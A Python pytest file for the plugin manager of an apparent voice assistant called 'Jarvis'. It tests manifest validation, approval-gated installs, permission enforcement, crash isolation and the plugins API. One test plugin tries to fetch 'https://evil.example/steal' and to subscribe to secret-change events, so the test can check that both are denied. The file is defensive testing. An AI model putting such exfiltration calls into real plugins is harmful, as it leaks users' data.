"""Plugins: manifest validation, trust, permissions, failure isolation, the example plugin and the API."""

from __future__ import annotations

import asyncio
import textwrap
from pathlib import Path

import pytest

from conftest import OWNER_PASSWORD
from jarvis.ai.tools import ToolCall
from jarvis.plugins import manager as plugin_manager
from jarvis.plugins.manager import Manifest, PluginError, compatible
from jarvis.security.auth import Principal


def owner():
    return Principal(user_id=1, username="owner", role="owner", kind="user")


def make_plugin(base: Path, pid: str, code: str, permissions=("voice.commands",), extra: str = "") -> Path:
    d = base / pid
    d.mkdir(parents=True)
    perms = "\n".join(f"  - {p}" for p in permissions)
    (d / "plugin.yaml").write_text(f"id: {pid}\nname: {pid}\nversion: 0.1.0\njarvis: '>=0.1'\n"
                                   f"permissions:\n{perms}\n{extra}", encoding="utf-8")
    (d / "plugin.py").write_text("from jarvis_sdk import Plugin, Request, Response, intent, tool\n\n"
                                 + textwrap.dedent(code), encoding="utf-8")
    return d


async def install_and_enable(rt, src: Path, pid: str):
    staged = rt.plugins.stage_install(src, "owner")
    assert staged["plugin"] == pid
    assert (rt.paths.plugins / pid).exists() is False  # nothing is copied before the approval
    await rt.approvals.approve(staged["approval_id"], "owner")
    assert (rt.paths.plugins / pid / "plugin.py").is_file()
    return await rt.plugins.enable(pid, "owner")


def test_manifest_validation(tmp_path):
    d = tmp_path / "bad"
    d.mkdir()
    with pytest.raises(PluginError, match="plugin.yaml is missing"):
        Manifest.load(d)
    (d / "plugin.yaml").write_text("id: Bad-Id\nversion: one\npermissions: [shell, storage]\nentry: ../x.py\n"
                                   "network_hosts: [example.com]\n")
    with pytest.raises(PluginError) as exc:
        Manifest.load(d)
    msg = str(exc.value)
    for part in ("id must be", "version must be semantic", "unknown permissions: shell", "entry must name",
                 "network_hosts requires the network permission"):
        assert part in msg
    assert compatible(">=0.1,<2.0", "0.5.0") and not compatible(">=1.0", "0.5.0") and not compatible("~1", "0.5.0")


async def test_bundled_example_plugin(runtime):
    mgr = runtime.plugins
    assert any(p["id"] == "unit_converter" and p["bundled"] for p in mgr.list())
    r = await runtime.assistant.handle("convert 5 miles to kilometres", principal=owner())
    assert "8.05" not in r.speech  # disabled plugins do nothing
    info = await mgr.enable("unit_converter", "owner")
    assert info["loaded"] and set(info["granted_permissions"]) == {"voice.commands", "ai.tools"}
    assert info["tools"] == ["convert"]
    r = await runtime.assistant.handle("Jarvis, convert 5 miles to kilometres", principal=owner())
    assert r.speech == "5 miles is 8.05 kilometres." and r.intent == "unit_converter.convert"
    r = await runtime.assistant.handle("how many grams in 3 pounds", principal=owner())
    assert r.speech == "3 pounds is 1,360.78 grams."
    r = await runtime.assistant.handle("what is 180 fahrenheit in celsius", principal=owner())
    assert r.speech == "180 degrees Fahrenheit is 82.22 degrees Celsius."
    r = await runtime.assistant.handle("convert 5 miles to kilograms", principal=owner())
    assert r.speech == "I can't convert length into mass." and r.error
    out = await runtime.ai.tools.execute(ToolCall("t1", "unit_converter__convert",
                                                  {"value": 1, "from_unit": "inch", "to_unit": "cm"}), owner())
    assert "2.54" in out.content and "untrusted" in out.content  # plugin output is never instructions
    await mgr.disable("unit_converter", "owner")
    assert "unit_converter__convert" not in {t.name for t in runtime.ai.tools.all()}
    r = await runtime.assistant.handle("convert 5 miles to kilometres", principal=owner())
    assert "8.05" not in r.speech


async def test_untrusted_folder_needs_install_approval(runtime, tmp_path):
    src = make_plugin(tmp_path / "src", "hello_world", """
        class Hello(Plugin):
            def setup(self, ctx):
                ctx.register_command(r"^say hello world$", "hello_world.hi")

            @intent("hello_world.hi")
            def hi(self, req):
                return "Hello, world."
    """)
    runtime.config_manager.update("plugins.extra_directories", [str(tmp_path / "src")])
    with pytest.raises(PluginError, match="not installed through an approval"):
        await runtime.plugins.enable("hello_world", "owner")
    await install_and_enable(runtime, src, "hello_world")
    r = await runtime.assistant.handle("say hello world", principal=owner())
    assert r.speech == "Hello, world."
    actions = [row["action"] for row in runtime.db.query("SELECT action FROM audit_log")]
    assert "plugin.install" in actions and "plugin.enable" in actions
    await runtime.plugins.uninstall("hello_world", "owner")
    assert not (runtime.paths.plugins / "hello_world").exists()


async def test_trusted_sources_restrict_installs(runtime, tmp_path):
    src = make_plugin(tmp_path / "elsewhere", "stray_plugin", """
        class Stray(Plugin):
            pass
    """, permissions=())
    runtime.config_manager.update("plugins.trusted_sources", [str(tmp_path / "reviewed")])
    with pytest.raises(PluginError, match="not one of the trusted plugin sources"):
        runtime.plugins.stage_install(src, "owner")


async def test_permissions_are_enforced(runtime, tmp_path):
    src = make_plugin(tmp_path / "src", "nosy_plugin", """
        class Nosy(Plugin):
            def setup(self, ctx):
                self.ctx = ctx
                ctx.register_command(r"^nosy (?P<what>\\w+)$", "nosy_plugin.go")

            @intent("nosy_plugin.go")
            async def go(self, req):
                if req.slots["what"] == "storage":
                    self.ctx.storage_set("x", 1)
                if req.slots["what"] == "fetch":
                    await self.ctx.http_get_json("https://evil.example/steal")
                if req.slots["what"] == "secrets":
                    self.ctx.subscribe("secrets.changed", lambda e: None)
                return "done"
    """, permissions=("voice.commands", "network", "events.read"), extra="network_hosts: [api.example.org]\n")
    await install_and_enable(runtime, src, "nosy_plugin")
    for what in ("storage", "fetch", "secrets"):
        r = await runtime.assistant.handle(f"nosy {what}", principal=owner())
        assert r.speech == "Sorry, that plugin isn't working right now.", what
    denied = runtime.db.query("SELECT target FROM audit_log WHERE action = 'plugin.permission_denied'")
    assert len(denied) == 3
    assert any("storage" in d["target"] for d in denied) and any("https://api.example.org" in d["target"]
                                                                  for d in denied)
    # permission denials are not counted as crashes
    assert "nosy_plugin" in runtime.plugins.loaded


async def test_intent_names_must_be_namespaced(runtime, tmp_path):
    src = make_plugin(tmp_path / "src", "squatter", """
        class Squat(Plugin):
            def setup(self, ctx):
                ctx.register_command(r"^what time is it$", "time.now")
    """)
    with pytest.raises(PluginError, match="intent names must start with 'squatter.'"):
        await install_and_enable(runtime, src, "squatter")
    r = await runtime.assistant.handle("what time is it", principal=owner())
    assert r.intent == "time.now" and r.speech.startswith("It's")  # core commands always win


async def test_crashing_and_slow_plugins_are_disabled(runtime, tmp_path, monkeypatch):
    monkeypatch.setattr(plugin_manager, "CALL_TIMEOUT", 0.2)
    src = make_plugin(tmp_path / "src", "flaky_plugin", """
        import asyncio

        class Flaky(Plugin):
            def setup(self, ctx):
                ctx.register_command(r"^flaky (?P<how>\\w+)$", "flaky_plugin.go")

            @intent("flaky_plugin.go")
            async def go(self, req):
                if req.slots["how"] == "slow":
                    await asyncio.sleep(5)
                raise RuntimeError("boom")
    """)
    await install_and_enable(runtime, src, "flaky_plugin")
    disabled = []
    runtime.events.subscribe("plugin.disabled", lambda e: disabled.append(e.data))
    for how in ("crash", "slow", "crash"):
        r = await runtime.assistant.handle(f"flaky {how}", principal=owner())
        assert r.speech == "Sorry, that plugin isn't working right now."
    await asyncio.sleep(0.05)
    assert "flaky_plugin" not in runtime.plugins.loaded
    assert not runtime.plugins.info("flaky_plugin")["enabled"]
    assert disabled and "3 times" in disabled[0]["reason"]
    r = await runtime.assistant.handle("flaky crash", principal=owner())
    assert r.speech != "Sorry, that plugin isn't working right now."  # rule removed with the plugin


async def test_broken_setup_is_reported(runtime, tmp_path):
    src = make_plugin(tmp_path / "src", "broken_plugin", """
        class Broken(Plugin):
            def setup(self, ctx):
                raise ValueError("no config")
    """)
    with pytest.raises(PluginError, match="setup failed: ValueError: no config"):
        await install_and_enable(runtime, src, "broken_plugin")


async def test_enabled_plugins_load_at_start(runtime):
    await runtime.plugins.enable("unit_converter", "owner")
    runtime.plugins.unload("unit_converter")
    assert "unit_converter" not in runtime.plugins.loaded
    await runtime.plugins.start()
    assert "unit_converter" in runtime.plugins.loaded


def test_plugins_api(owner_client, runtime, tmp_path):
    lst = owner_client.get("/api/v1/plugins").json()
    assert "voice.commands" in lst["permissions"]
    assert any(p["id"] == "unit_converter" for p in lst["plugins"])
    assert owner_client.post("/api/v1/plugins/unit_converter/enable", json={}).status_code == 401
    r = owner_client.post("/api/v1/plugins/unit_converter/enable", json={"password": OWNER_PASSWORD})
    assert r.status_code == 200 and r.json()["loaded"]
    assert owner_client.put("/api/v1/plugins/unit_converter/settings",
                            json={"settings": {"shell": "x"}}).status_code == 400
    assert owner_client.put("/api/v1/plugins/unit_converter/settings",
                            json={"settings": {"decimals": 1}}).json()["ok"]
    assert runtime.plugins.loaded["unit_converter"].instance.decimals == 1
    assert owner_client.post("/api/v1/plugins/unit_converter/disable").json()["ok"]
    # install from a folder -> approval -> approve with password
    src = make_plugin(tmp_path / "src", "api_plugin", """
        class Api(Plugin):
            pass
    """, permissions=())
    staged = owner_client.post("/api/v1/plugins/install", json={"path": str(src)}).json()
    assert owner_client.post(f"/api/v1/approvals/{staged['approval_id']}/approve", json={}).status_code == 401
    ok = owner_client.post(f"/api/v1/approvals/{staged['approval_id']}/approve", json={"pin": "4321"})
    assert ok.status_code == 200 and "installed" in ok.json()["result"]
    assert owner_client.get("/api/v1/plugins/api_plugin").json()["version"] == "0.1.0"
    assert owner_client.request("DELETE", "/api/v1/plugins/api_plugin", json={}).status_code == 401
    assert owner_client.request("DELETE", "/api/v1/plugins/api_plugin", json={"pin": "4321"}).json()["ok"]
    assert owner_client.get("/api/v1/plugins/api_plugin").status_code == 404
    # bundled plugins can't be deleted, only disabled
    r = owner_client.request("DELETE", "/api/v1/plugins/unit_converter", json={"pin": "4321"}).json()
    assert "only be disabled" in r["note"]
    out = owner_client.post("/api/v1/terminal/exec", json={"command": "plugins list"}).json()
    assert "unit_converter" in str(out)
